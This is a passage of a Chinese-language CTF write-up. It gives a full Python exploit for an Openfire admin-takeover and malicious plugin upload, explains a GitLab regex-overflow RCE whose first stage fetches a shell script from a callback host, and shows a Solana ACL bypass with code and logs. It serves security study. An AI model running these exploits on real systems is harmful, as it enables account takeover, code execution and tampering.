<iq type="set" id="pwd1"><query xmlns="jabber:iq:register"><username>admin</username><password>[REDACTED_NEW_PASSWORD]</password></query></iq>
```

第二行显示的是待编码输入的说明，并非真正发送的 Base64 字节。脚本还绑定资源 `laboris`。

**运行记录：** 未登录首页起初返回 HTTP 200，页面没有目标标记；随后脚本输出：

```txt
Baseline: HTTP 200, marker absent
[1/5] Registered distinct Unicode account
[2/5] Bound XMPP session as admin@192.168.247.128/laboris
[3/5] Updated admin password using the impersonated XMPP session
[4/5] Authenticated to the admin HTTP console
[5/5] Verified public homepage: http://192.168.247.128:9090/ -> Hacked by Laboris
```

**未登录访问插件管理页的请求与响应：** `JSESSIONID` 已脱敏，以下 cookie 不可直接重放：

```http
GET /plugin-admin.jsp HTTP/1.1
Host: 192.168.247.128:9090
Connection: close
```

```http
HTTP/1.1 302 Found
Date: Sat, 28 Nov 2026 05:37:22 GMT
Content-Security-Policy: default-src 'self'; style-src 'self' 'unsafe-inline'; script-src 'self' 'unsafe-inline' 'unsafe-eval'; base-uri 'self'; form-action 'self'; img-src 'self' igniterealtime.org;
X-Frame-Options: SAMEORIGIN
Set-Cookie: JSESSIONID=[REDACTED_JSESSIONID]; Path=/; HttpOnly
Expires: Thu, 01 Jan 1970 00:00:00 GMT
Location: /login.jsp?url=%2Fplugin-admin.jsp
Content-Length: 0
Connection: close
```

**验证记录说明：** 插件安装的 `POST /plugin-admin.jsp` 及其响应未保留原始抓包。下面脚本中的 `http_install` 与 `multipart` 展示了请求字段和 JAR 的构造，不能将其当作实际捕获的流量。

**独立访问公开首页的请求与响应：**

```http
GET / HTTP/1.1
Host: 192.168.247.128:9090
Connection: close
```

```http
HTTP/1.1 200 OK
Date: Sat, 28 Nov 2026 05:31:50 GMT
Content-Security-Policy: default-src 'self'; style-src 'self' 'unsafe-inline'; script-src 'self' 'unsafe-inline' 'unsafe-eval'; base-uri 'self'; form-action 'self'; img-src 'self' igniterealtime.org;
Last-Modified: Sat, 28 Nov 2026 05:22:16 GMT
Content-Type: text/html
Accept-Ranges: bytes
Connection: close

<!doctype html><html><body>Hacked by Laboris</body></html>
```

公开首页的 200 响应说明页面确实被改写，但它不能替代缺失的插件上传抓包。

**完整 Python PoC：**

```py
#!/usr/bin/env python3
"""Unauthenticated HappyCMS/Openfire 5.1.2 lab exploit.

Runs from a fresh snapshot with no target credentials or SSH access. It
registers a Unicode username, authorizes an XMPP session as admin, changes
the admin password through in-band registration, and uploads a small Openfire
plugin that replaces the public port-9090 homepage with the required marker.
"""

import argparse
import base64
import io
import json
import os
import re
import secrets
import socket
import ssl
import sys
import tempfile
import time
import urllib.parse
import urllib.request
import xml.etree.ElementTree as ET
from http.cookiejar import CookieJar
from pathlib import Path
from zipfile import ZIP_DEFLATED, ZipFile


MARKER = "Hacked by Laboris"
LOOKALIKE = "adm\u0131n"  # U+0131 dotless i; distinct under nodeprep.
CLASS_B85 = "%Ko~(0000%09FbB0ssRC00ayG1po#C01#?nc404UVQyzHPhx6iV{`!k20UqQX>>jT00Sr~Rtf+J00{>G3Jd@X01N>D3~FI^VJ~TKFGgu>WdQ&NbZ<~$bZ7wp7APr9YGHO^FK%gXFJ@_MWiL=+bZ9#W01g2F8ZIs`VPtJ-ZZCIbVqtJ_FKKRMWq2-VbZu-401yBX2LKWb022Td0RR$eVRm6JZfS2XW@&6?FHm80XaN8Ra%FRGY<6V<04OL-YGHO^FKl6MXD?H9a%pa7J1I<RVRm6JZfS2XW@&6?FHm80Xgdo45C9eo02crZ0RRbZZ*py6Y-xIB2ml!Y06RP(WN%}1d2nSQXmo9CK0Ii2ZEQX~VsB)5K1g9>Yh`30VtF7;VPbD`X>&X;VsB)5K0GgIbZu-t3JCxk02~JZ9Si^-03QJWA!=cEVJ~iJZ!cqLVRCb2bT3nMVQyq$a%4kjVRCb2baMd!1yxi=UpN5(8cb?oc404WX>TuMXkl`5Wppn?Xkl`5Wpq0S03iVY7;0g5VJ~iJZ!czPY-KM`aAj^!aCB*JZVCV+03-(hB@6&204D(e6KY|0VJ~iJZ!czPY-KM-X>4V40RRhka%psBQ*?4^Zf5}icPLD1VRm6JZfS2XW@&6?FHm80Xgf@5VRm6JY+-I^FGFZya#Lk-b!Bd2Wjjo2VRm6JZfS2XV`yP=b7gcdLug@gb7gcpTTE(Uc404WX>TuPX>4ULPjF>!PjGZ;Z*Ds&Olo0vVJ~iJZ!czPY-KM{VRUFa2LLGn0269qc404RZ!bwtMR;RnaCB*JZU+D>0RSIrVRm6JY+-I^FG*}{WoKb*Q*>c;Wkq;nWpH$9Z*B?zEdVYD051#xFaR+D01#?nc404UVQyzHQ*?4^Zf5}i2X<j>b!AUx0RSc_Olo0vVJ~c9Zf7q~Vrpe$bUP_bYGHO^FKl6MXD?H9a%pa7I}!i@05c2#GypXL02ggxYh^=kZew9|S7~%;LvL<#bYX6Ea{&M*C`@W$c404UVQyzHQ*?4^Zf83wOlo0vVJ~c9Zf7r3baH8KXFCc2DgZYO00jUz0RSo}Olo0vVJ~c9Zf7r3baH8KXFE)4VRm6JY+-I^FH~r9Z+Bs0Y-KwsRtEq&0RR<jVPbD`X>%`3VPbD`X>(9)b!TaA2LL<)04i^CXD@1Lc4c#KW^{L9a%C@XaAj_0X>w&RV{dMBVQFq<axYM9b!TaA0RRL;Z)9Zw01r%QZe>n&ZDM6|RAFLlWdQ&XX>MtBX<=+>dSy^-b!TaA0RTiOOmA{$FKTIaWpi(4ba!ELWiM}VWo~9^a%C@LZ*Fv9X>Mh5FHmfCXK8LtVQyh(WpX=AYGHO^FKKTtMrmwiJ1JHH01Z=gVPk7eVQ^GoVr*px07C%)F>i8bFKTIaWpi(4ba!ELWiM}VWo~9^a%C@LZ*Fv9X>Mh5FHmfCXK8LtVQyh(WpV)k4P<3=baHQbP;7N)X>I`k3R7=&a${viX>4Ty01`}LVsCP3b5Lw`XK8LOYGHO^0RRv}Z*O#SbaG*EO=WawZ)9@_07(G=B13O=Y-AvAZ*(AaaAaY0WguZ>ZE0>GXm4$0aA9X<Iv@cL1^`P6089W)2LMhC05kwk0RSXwVRm6JY+-I^FKKReZ);^QQ*?4^Zf8SpZew9|Mqy)gZ*qA70GKFDYGHO^FKl6MXD?}Pc5iECFHL21Xm4alVQyq>WpgA<Z*OaLa63$DVRm6JY+-I^FH>}KX>MmbOlo0vVJ~c9Zf7rPZgy{LWiL%-bZBp6RC#b^J4|X}c404UVQyzHQ*?4^Zf84NOlo0vVJ~c9Zf7q~Vrpe$bUP_bYGHO^FKl6MXD?}Pc5iECFGFE$Y*T4;Wjg@?3`uToWpYDoVRLh3a|ZxY0RSaxVRm6JY+-I^FKKReZ);^QO=WawZ)8YeZe(m_b0kb}Z)<gM2LMz703K>#c404UVQyzHX>N9JYh^D@Wprq7WJqCdWNc+~0RRR}Z*OaLZ~!p?IRF9x0RTGy000930RRO61^@v7Jpcdz9RL9U0RR911uC}y0kHr80096#000060096101E&C06zdg0096!0001!00aO90000uEVcj#5)HWk4*~$W02KiMPAw7`vH%(by#OG%03uhX02n$1y8tR#Ew}(Ix&Sf&02u_g05-p|0096I03QG%04M+g06qW!03rYg0000E00saL01E&R01*HZ03QGs03rYt03-kw05<>_06_o%02u%R{{SKY1P1^)2LM6`00;*F5C8!O04Njy0RTh*1^@v7Jpcdz82|tP0RR910kHr80096#000060096102}}V07U=*00IC;07n1-00;m907?J>07w8(0000A0096|08;=}02u"
PLUGIN_XML = """<?xml version="1.0" encoding="UTF-8"?>
<plugin>
  <class>laboris.LaborisPlugin</class>
  <name>Laboris Homepage</name>
  <description>HappyCMS lab verification payload</description>
  <author>Laboris</author>
  <licenseType>apache</licenseType>
  <version>1.0.0</version>
  <date>2026-11-28</date>
  <minServerVersion>5.1.0</minServerVersion>
</plugin>
"""
STREAM = (
    '<stream:stream to="{domain}" xmlns="jabber:client" '
    'xmlns:stream="http://etherx.jabber.org/streams" version="1.0">'
)


class ExploitError(Exception):
    pass


class Xmpp:
    def __init__(self, host, port):
        self.sock = socket.create_connection((host, port), timeout=10)
        self.sock.settimeout(10)
        self.buf = b""

    def send(self, xml):
        self.sock.sendall(xml.encode("utf-8"))

    def until(self, marker):
        while marker not in self.buf:
            data = self.sock.recv(65536)
            if not data:
                raise ExploitError("XMPP connection closed unexpectedly")
            self.buf += data
            if len(self.buf) > 2_000_000:
                raise ExploitError("XMPP response too large")
        end = self.buf.index(marker) + len(marker)
        result, self.buf = self.buf[:end], self.buf[end:]
        return result

    def iq(self, stanza_id):
        pattern = re.compile(rb"<iq\b[^>]*\bid=[\"']" + stanza_id.encode() + rb"[\"'][^>]*>")
        while True:
            found = pattern.search(self.buf)
            if found:
                start = found.start()
                if self.buf[found.end() - 2:found.end()] == b"/>":
                    end = found.end()
                else:
                    closing = self.buf.find(b"</iq>", found.end())
                    end = closing + len(b"</iq>") if closing >= 0 else -1
                if end >= 0:
                    xml, self.buf = self.buf[start:end], self.buf[end:]
                    return ET.fromstring(xml)
            data = self.sock.recv(65536)
            if not data:
                raise ExploitError("XMPP connection closed while awaiting IQ")
            self.buf += data
            if len(self.buf) > 2_000_000:
                raise ExploitError("XMPP IQ response too large")

    def stream(self, domain):
        self.send(STREAM.format(domain=domain))
        header = self.until(b"</stream:features>").decode("utf-8", "replace")
        match = re.search(r'<stream:stream[^>]+\bfrom="([^"]+)"', header)
        return match.group(1) if match else domain

    def tls(self, domain):
        self.send('<starttls xmlns="urn:ietf:params:xml:ns:xmpp-tls"/>')
        response = self.until(b"/>")
        if b"<proceed " not in response:
            raise ExploitError("XMPP server refused STARTTLS")
        context = ssl.create_default_context()
        context.check_hostname = False
        context.verify_mode = ssl.CERT_NONE
        self.sock = context.wrap_socket(self.sock, server_hostname=domain)
        self.sock.settimeout(10)
        self.buf = b""
        self.stream(domain)

    def close(self):
        try:
            self.send("</stream:stream>")
        except OSError:
            pass
        self.sock.close()


def error_condition(iq):
    for element in iq.iter():
        if element.tag.endswith("}error"):
            for child in element:
                if not child.tag.endswith("}text"):
                    return child.tag.rsplit("}", 1)[-1]
    return "unknown"


def require_result(iq, action):
    if iq.attrib.get("type") != "result":
        raise ExploitError(f"{action}: IQ {iq.attrib.get('type')} ({error_condition(iq)})")


def state_path(host):
    safe = re.sub(r"[^A-Za-z0-9_.-]", "_", host)
    return Path(tempfile.gettempdir()) / f"happycms-laboris-{os.getuid()}-{safe}.json"


def save_state(path, host, password):
    fd, temporary = tempfile.mkstemp(prefix=".happycms-laboris-", dir=path.parent)
    try:
        os.fchmod(fd, 0o600)
        with os.fdopen(fd, "w", encoding="utf-8") as output:
            json.dump({"host": host, "password": password}, output)
        os.replace(temporary, path)
    finally:
        if os.path.exists(temporary):
            os.unlink(temporary)


def load_state(path, host):
    try:
        value = json.loads(path.read_text(encoding="utf-8"))
    except (FileNotFoundError, ValueError):
        return None
    return value.get("password") if value.get("host") == host else None


def xmpp_register(host, port, domain, path):
    password = secrets.token_urlsafe(24)
    con = Xmpp(host, port)
    try:
        server_domain = con.stream(domain)
        con.tls(server_domain)
        con.send(
            '<iq type="set" id="reg1"><query xmlns="jabber:iq:register">'
            f"<username>{LOOKALIKE}</username><password>{password}</password>"
            "</query></iq>"
        )
        reply = con.iq("reg1")
        if reply.attrib.get("type") == "result":
            save_state(path, host, password)
            print("[1/5] Registered distinct Unicode account")
            return password, server_domain
        if error_condition(reply) == "conflict":
            known = load_state(path, host)
            if known:
                print("[1/5] Reusing account created by an earlier run")
                return known, server_domain
            raise ExploitError(
                "Unicode account already exists and its password is unknown; "
                "restore a clean target snapshot"
            )
        require_result(reply, "XMPP registration")
    finally:
        con.close()


def xmpp_take_admin(host, port, domain, password):
    con = Xmpp(host, port)
    try:
        server_domain = con.stream(domain)
        con.tls(server_domain)
        plain = base64.b64encode(f"admin\0{LOOKALIKE}\0{password}".encode()).decode()
        con.send(
            '<auth xmlns="urn:ietf:params:xml:ns:xmpp-sasl" '
            f'mechanism="PLAIN">{plain}</auth>'
        )
        response = con.until(b">")
        while b"<success" not in response and b"<failure" not in response:
            response += con.until(b">")
        if b"<failure" in response:
            raise ExploitError("SASL admin authorization failed")
        con.buf = b""
        con.stream(server_domain)
        con.send(
            '<iq type="set" id="bind1">'
            '<bind xmlns="urn:ietf:params:xml:ns:xmpp-bind">'
            '<resource>laboris</resource></bind></iq>'
        )
        reply = con.iq("bind1")
        require_result(reply, "XMPP resource binding")
        jid = reply.findtext(".//{urn:ietf:params:xml:ns:xmpp-bind}jid")
        if not jid or jid.split("@", 1)[0] != "admin":
            raise ExploitError(f"SASL bound unexpected identity: {jid!r}")
        print(f"[2/5] Bound XMPP session as {jid}")

        new_password = secrets.token_urlsafe(24)
        con.send(
            '<iq type="set" id="pwd1"><query xmlns="jabber:iq:register">'
            f"<username>admin</username><password>{new_password}</password>"
            "</query></iq>"
        )
        require_result(con.iq("pwd1"), "admin password update")
        print("[3/5] Updated admin password using the impersonated XMPP session")
        return new_password
    finally:
        con.close()


def http_get(opener, url):
    with opener.open(url, timeout=12) as response:
        return response.geturl(), response.read(4_000_000)


def http_post(opener, url, data, content_type):
    request = urllib.request.Request(
        url, data=data, headers={"Content-Type": content_type}, method="POST"
    )
    with opener.open(request, timeout=20) as response:
        return response.geturl(), response.read(4_000_000)


def cookie_value(jar, name):
    for cookie in jar:
        if cookie.name == name:
            return cookie.value
    raise ExploitError(f"server did not issue {name} cookie")


def plugin_archive():
    class_bytes = base64.b85decode(CLASS_B85)
    output = io.BytesIO()
    with ZipFile(output, "w", ZIP_DEFLATED) as jar:
        jar.writestr("plugin.xml", PLUGIN_XML)
        jar.writestr("classes/laboris/LaborisPlugin.class", class_bytes)
    return output.getvalue()


def multipart(csrf, jar_bytes):
    boundary = "----Laboris" + secrets.token_hex(12)
    body = io.BytesIO()
    for name, value in (("uploadplugin", "true"), ("csrf", csrf)):
        body.write(f"--{boundary}\r\n".encode())
        body.write(f'Content-Disposition: form-data; name="{name}"\r\n\r\n'.encode())
        body.write(value.encode() + b"\r\n")
    body.write(f"--{boundary}\r\n".encode())
    body.write(
        b'Content-Disposition: form-data; name="uploadfile"; filename="laboris.jar"\r\n'
        b"Content-Type: application/java-archive\r\n\r\n"
    )
    body.write(jar_bytes + b"\r\n")
    body.write(f"--{boundary}--\r\n".encode())
    return body.getvalue(), f"multipart/form-data; boundary={boundary}"


def http_install(host, http_port, password):
    base = f"http://{host}:{http_port}/"
    cookies = CookieJar()
    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cookies))
    http_get(opener, base + "login.jsp")
    login = urllib.parse.urlencode(
        {"username": "admin", "password": password, "login": "true", "csrf": cookie_value(cookies, "csrf")}
    ).encode()
    http_post(opener, base + "login.jsp", login, "application/x-www-form-urlencoded")
    url, _ = http_get(opener, base + "plugin-admin.jsp")
    if urllib.parse.urlparse(url).path != "/plugin-admin.jsp":
        raise ExploitError(f"admin HTTP login failed; ended at {url}")
    print("[4/5] Authenticated to the admin HTTP console")
    body, content_type = multipart(cookie_value(cookies, "csrf"), plugin_archive())
    url, _ = http_post(opener, base + "plugin-admin.jsp", body, content_type)
    if "uploadsuccess=true" not in url:
        raise ExploitError(f"plugin upload was rejected; ended at {url}")
    return base


def verify_homepage(base):
    deadline = time.monotonic() + 45
    while time.monotonic() < deadline:
        try:
            with urllib.request.urlopen(base + "?check=" + secrets.token_hex(4), timeout=8) as response:
                body = response.read(1_000_000).decode("utf-8", "replace")
                if response.status == 200 and MARKER in body:
                    print(f"[5/5] Verified public homepage: {base} -> {MARKER}")
                    return
        except OSError:
            pass
        time.sleep(1)
    raise ExploitError("plugin was accepted, but public homepage did not change within 45 seconds")


def main():
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("host", help="target IP, for example 192.168.247.128")
    parser.add_argument("--xmpp-port", type=int, default=5222)
    parser.add_argument("--http-port", type=int, default=9090)
    parser.add_argument("--domain", help="XMPP domain; defaults to target IP")
    args = parser.parse_args()
    domain = args.domain or args.host
    base = f"http://{args.host}:{args.http_port}/"
    with urllib.request.urlopen(base, timeout=10) as response:
        old = response.read(1_000_000).decode("utf-8", "replace")
        if MARKER in old:
            print(f"Homepage already contains {MARKER}: {base}")
            return
        print(f"Baseline: HTTP {response.status}, marker absent")
    password, server_domain = xmpp_register(
        args.host, args.xmpp_port, domain, state_path(args.host)
    )
    new_admin_password = xmpp_take_admin(
        args.host, args.xmpp_port, server_domain, password
    )
    verify_homepage(http_install(args.host, args.http_port, new_admin_password))
    state_path(args.host).unlink(missing_ok=True)


if __name__ == "__main__":
    try:
        main()
    except (ExploitError, OSError, ssl.SSLError, ET.ParseError) as error:
        print(f"error: {error}", file=sys.stderr)
        sys.exit(1)
```

## gitlab-org

### 解题思路

这道题给了一个低权限的 `player` 账号，以及它能写入的 `player/notes` 项目。最初我从公开的 Org 文件入手，顺着正则编译往下找；继续看项目配置后，发现 GitLab 的 Kubernetes Agent（KAS）授权匹配也会把项目里的字符串送进 Ruby 的正则引擎。

利用链分两部分：先在自己项目的 agent 配置中放入恶意环境匹配模式，再通过 CI 的 `environment.name` 提供匹配对象。推送代码创建流水线时，GitLab 会在服务端展开环境名并筛选 agent 授权，期间触发 Onigmo 的整数溢出。适配题目中的 Ruby 构建后，可以让 GitLab 进程执行命令。

实测环境是 GitLab EE 16.11.10、Ruby 3.1.4、amd64。这条链需要题目提供的 `player` 凭据，以及对自己项目的写权限；不需要管理员权限或 CI runner。正则字节码、寄存器槽位和 gadget 偏移都依赖题目构建，不能直接套到其他版本。

### 原理分析

#### 从项目配置走到环境匹配器

Agent 的配置文件位于 `.gitlab/agents/qwb-lab/config.yaml`。其中 `ci_access.projects[].environments` 是允许访问该 agent 的环境模式，项目作者可以修改；CI 配置的 `environment.name` 则决定当前 job 请求的是哪个环境。下面省略了载荷本身，只保留两个输入的位置：

```yaml
# .gitlab/agents/qwb-lab/config.yaml
ci_access:
  projects:
    - id: player/notes
      environments:
        - "<由脚本生成的模式>"
```

```yaml
# .gitlab-ci.yml
stages: [deploy]
variables:
  PAYLOAD: "<由脚本生成的环境名>"
bridge_probe:
  stage: deploy
  environment:
    name: $PAYLOAD
  trigger:
    project: player/notes
    branch: qwb-nonexistent
```

重点不是让这个 bridge job 真的跑起来。推送触发 `PostReceive` 后，GitLab 在创建流水线的种子阶段就会计算变量、展开环境名并生成 Kubernetes 相关变量；agent 的授权筛选随之发生。这一步在环境记录的后续校验之前，所以不能只看环境名称最终是否合法，也不需要等待 runner 执行 job。

授权筛选最终调用 `Gitlab::Ci::EnvironmentMatcher`。下面是题目 GitLab 16.11.10 中关键的几行：

```ruby
def wildcard_match?(environment)
  return false unless wildcard?

  wildcard_regex.match?(environment)
end

def wildcard?
  pattern.include?('*')
end

def wildcard_regex
  @wildcard_regex ||= Regexp.new(pattern.gsub('*', '.*'))
end
```

这里本来想支持 `*` 通配符，但替换之后直接用 `Regexp.new` 编译了整个字符串，其他正则元字符并没有转义。我把唯一的 `*` 藏在正则注释 `(?#𐐀*)` 中，替换后成为 `(?#𐐀.*)`：既能进入通配符分支，又不会破坏后面的载荷结构。KAS 同步后，GraphQL 查询也确认恶意模式已进入 agent 授权配置。

#### 短正则如何撑爆编译长度

底层问题在 Ruby 自带的 Onigmo。上游 Ruby 3.1.4 的 `regcomp.c` 中，量词展开的大小判断包含下面的乘法（这里引用上游源码解释机制，并不把它当作靶机软件包源码的逐字节副本）：

```c
(tlen + SIZE_OP_PUSH) * qn->upper <= QUANTIFIER_EXPAND_LIMIT_SIZE
```

`tlen` 和参与计算的长度使用有符号整数。精心构造重复项后，这个乘法越过 32 位有符号整数上限，展开大小判断得到错误结果，编译器便继续生成大量正则字节码。研究记录中的 `{60791}` 会将每份约 35,327 字节的内容重复 60,791 次；加上其余部分，总计约 2,147,563,809 字节。原始模式只有 404 个 UTF-8 字节，经过 `*` 替换后是 405 字节，匹配用的环境名是 102 字节。这里的编译大小来自隔离 Ruby 实验的记录，原始编译输出没有保留。

生成的大字节码又让交替分支的跳转偏移发生回绕，落进我们能控制的字符类位图。之后利用 Onigmo 的字节码操作，把环境名中的命令指针写入保存的 `r12`，再把返回地址改成目标 `libruby` 中的 shell 执行 gadget。研究过程中在隔离的靶机 Ruby 进程里确认过相关寄存器和返回地址槽位；这些偏移只适用于本次测试的 amd64 构建。

字符类位图的构造参考了 Rapid7 的 [CVE-2026-97229 PoC](https://github.com/jburgess-r7/CVE-2026-97229-PoC)，再针对题目里的 Ruby 3.1.4 调整布局。其原始入口与这里的 KAS 环境匹配路径不同；[Ruby 官方说明](https://www.ruby-lang.org/en/news/2026/10/23/regexp-fixes-for-gitlab-cves/)介绍了同类 Onigmo 编译长度问题，这里不把其他入口的 CVE 编号直接归给本题 KAS 路径。

### 利用与验证

完整利用过程是：写入 agent 和 CI 配置，启动临时 `agentk`，等待 KAS 同步模式，再推送空提交触发自动流水线。第一阶段从攻击机拉取 shell 脚本，随后在 GitLab 进程上下文运行 `gitlab-rails runner`，创建一条内容为 `Hacked by Laboris` 的系统公告。

2026 年 11 月 28 日的实验记录显示，完整脚本收到了 `exit=0` 和 `broadcast_id=1`；之后独立匿名访问 `/`，跳转到 `/users/sign_in`，页面返回 HTTP 200 且包含这段文字。页面变化来自系统公告数据，不是直接改写登录页模板。隔离 Ruby 实验另有 `uid=998(git)` 的记录，但完整网络利用没有单独保存该次进程的 UID；原始 Git HTTP 报文和完整终端输出也没有保留。

[下载 gitlab-org 利用脚本](gitlab-org-poc.zip)。压缩包保留了触发脚本和对应的 Onigmo 载荷生成器；本地靶机地址已替换为示例地址，口令通过环境变量传入。需要 Python、`requests`、Git、Docker 和题目对应版本的 `agentk`，回调地址必须能被靶机访问，且第一阶段命令长度不能超过 28 字节：

```bash
python3 -m pip install requests
read -r -s -p 'player password: ' QWB_PLAYER_PASSWORD; printf '\n'
export QWB_PLAYER_PASSWORD
python3 gitlab_org_exp.py \
  --url http://192.0.2.10 \
  --callback-host 192.0.2.20 --callback-port 8000
```

示例 IP 换成自己的靶机和回调地址。脚本会尝试恢复 CI 与 agent 配置、撤销临时 token 并清理容器；公告则会保留到结束时间或恢复快照。正则编译约需 2 GiB 内存，测试时也可能使 worker 崩溃。

## magic

### 解题思路

`magic` 是一套基于 Solana 的链上石头剪刀布竞技场。题目让我们上传自己的 agent，与守擂机器人打 100 局；展示说明要求胜场**超过 90**，也就是至少赢 91 局。

如果只是让 agent 固定出拳，胜率显然不够。顺着裁判的调用流程看下去，有两个可以组合的点：一是私有出拳账户的 ACL 更新没有检查旧成员是否签名，可以先把自己的钱包加进去，读到机器人的手势；二是裁判调用 agent 后，按 agent 地址查找最近一笔成功交易的返回值，却没有绑定自己刚提交的交易签名。于是我们可以在读到机器人出拳后，再发一笔返回克制手势的 agent 交易。

本地完整运行取得了 **100 胜、0 负、0 平**。这两处缺陷是组合利用：能读取手势不代表能单独控制裁判的选择，反过来只覆盖返回值也不知道该出什么。

### 原理分析

#### 比赛入口和私有账户

1337 端口先给出一个 24 位 SHA-256 工作量证明，通过后接收一行 Base64 编码的 Solana SBF agent，接着提供 `PLAY` 和 `STATUS`。每一局，裁判先提交守擂机器人的 `make_choice`，然后调用我们的 agent；正常 agent 返回的数据必须是 `0`、`1` 或 `2` 中的一个字节。

守擂方选择保存在 `PlayerChoice` PDA 中。账户数据前 8 字节是 discriminator，偏移 `48` 是 `Option` 标签，`49` 是手势值：标签为 `1` 时，后一个字节才是已提交的选择。直接通过 QFS 查询时，普通测试钱包看不到这个私有账户；机器人公钥和比赛 ID 是公开的，但机器人私钥并不在我们手里。

#### ACL 更新只认公钥，没有检查签名

继续分析 ACL 程序，发现权限更新指令的 discriminator 是 `7`。当被保护账户本身没有签名时，程序会遍历现有的可变成员，比较传入的 authority 公钥；问题在于，匹配后没有检查这个 authority 是否签名。

因此，交易可以由我们自己的钱包签名，把守擂机器人的公钥作为**只读、非签名**的 authority 传入，再将可变成员替换成自己的钱包。下面把实际利用脚本中的更新指令简化成单个新成员，便于看清账户权限：

```python
payload = struct.pack("<Q", 7) + b"\x01" + b"\x03" + bytes(payer.pubkey())
metas = [
    AccountMeta(payer.pubkey(), True, True),   # 自己的钱包签名并付款
    AccountMeta(bot, False, False),            # 机器人公钥，不签名
    AccountMeta(choice, False, False),
    AccountMeta(permission, False, True),
    AccountMeta(VAULT_ID, False, True),
    AccountMeta(MAGIC_ID, False, False),
]
```

指令数据依次是小端 `u64` 的 `7`、私有标志 `01`、成员标志 `03` 和自己的 32 字节公钥。QFS 对 ACL 程序指令的处理允许这次更新通过；之后再携带自己钱包对应的 QFS token 查询 `PlayerChoice`，就能读取出拳。这里仍然需要自己的钱包和有效 token，并非匿名读取。

有一组单独的 ACL 验证：更新前读取返回 `value: null`，更新后返回完整的 58 字节账户，随后恢复原 ACL。那次使用的是已停止比赛的账户，其选择标签为 `None`；它证明了越权读取，但没有单独证明读到了进行中一局的手势。后面的 100 局综合运行才覆盖了实时读取。

#### 裁判读取了哪一笔 agent 交易

裁判提交 agent 调用后，等待交易确认并暂停约 350 ms，然后按 agent 程序地址查询最近的成功交易，再读取该交易的 `returnData`。它会检查返回数据的程序 ID 和字节格式，却没有比较交易签名是否等于裁判刚发出的那一笔。只要在窗口内向同一个 agent 再提交一笔成功交易，就有机会让裁判读到后者的返回值。

我们的 agent 很简单：裁判使用正常回合数据调用时返回 `0`；额外交易的数据以 `MAGC` 开头时，返回后面指定的手势字节。以下是实际使用的 Rust agent 核心逻辑：

```rust
let choice = if data.len() >= 5 && &data[..4] == b"MAGC" && data[4] < 3 {
    data[4]
} else {
    0
};
set_return_data(&[choice]);
```

每局先修改 ACL，再发送 `PLAY`；轮询到账户中机器人手势和 agent 地址上的新交易后，计算 `(bot_move + 1) % 3`，提交 `MAGC || winning_move || nonce`。nonce 用于让额外交易各不相同。裁判结算时会恢复机器人权限，所以下一局需要重复 ACL 更新。

### 利用与验证

组合脚本中最关键的是每局的先后顺序：

```python
access = ensure_access(rpc, token, payer, bot, choice, permission)
baseline = latest_signatures(rpc, agent, None)
watermark = baseline[0] if baseline else None
io.sendline(b"PLAY")

# 等待机器人出拳，并观察 agent 地址上出现的新交易。
while time.monotonic() - start < 2.0:
    value = read_choice(rpc, token, choice)
    if value.get("disc_ok") and value.get("option") == 1 and value.get("move") in (0, 1, 2):
        bot_move = value["move"]
    signatures = latest_signatures(rpc, agent, watermark)
    if signatures:
        judge_signature = signatures[0]
    if bot_move is not None and judge_signature is not None:
        break
    time.sleep(0.005)

winning = (bot_move + 1) % 3
injection = send_move(rpc, token, payer, agent, winning, round_num)
```

上面为便于说明省略了计时初始化和超时处理，完整脚本保留了它们。日志中的交易签名只有前缀，也没有保存裁判取回交易的完整 RPC 记录，因此我把这些日志和逆向得到的裁判逻辑一起作为组合利用的依据；独立验证裁判缺陷的单局脚本当时只做了语法检查，并未实际运行。

2026 年 11 月 29 日的完整运行日志末尾如下：

```text
round 98: bot=1 reply=2 ... ok: round 98 — you scissors vs bot paper — win (98W/0L/0T)
round 99: bot=0 reply=1 ... ok: round 99 — you paper vs bot rock — win (99W/0L/0T)
round 100: bot=1 reply=2 ... ok: round 100 — you scissors vs bot paper — win (100W/0L/0T)
scoreboard after 100: 100W/0L/0T cleared=True
```

省略号代替每行的签名前缀和耗时；`/state` 同时记录 `round=100`、`finished=true` 和 `cleared=true`。页面显示的达标线是 90，但题目展示说明写的是“超过 90”，这次 100 胜满足两者。

![Magic Arena 本地验证完成 100 局全胜的页面](magic-success.png)

[下载 magic 利用脚本与 agent](magic-poc.zip)。压缩包包含 100 局脚本、所需辅助脚本、agent 源码和用于本次环境的 SBF v0 构建物；本地靶机地址已替换为示例地址。运行前需要准备自己的 32 字节钱包种子，以及对应的有效 QFS JWT，分别放在本地私有文件中。实验中通过 QFS 的 `/auth/challenge` 和 `/auth/login` 使用自己的钱包签名登录；脚本包本身不负责申请 token：

```bash
python3 -m venv .venv
. .venv/bin/activate
python -m pip install -r requirements.txt
python solve.py --host 192.0.2.10 \
  --rpc http://192.0.2.10:6699/ --web http://192.0.2.10:8080 \
  --seed-file "$SEED_FILE" --token-file "$QFS_TOKEN_FILE" --rounds 100
```

把示例地址改为靶机地址。上传 agent 会开启新比赛并重置网页比分；钱包种子和 token 不包含在脚本包里。
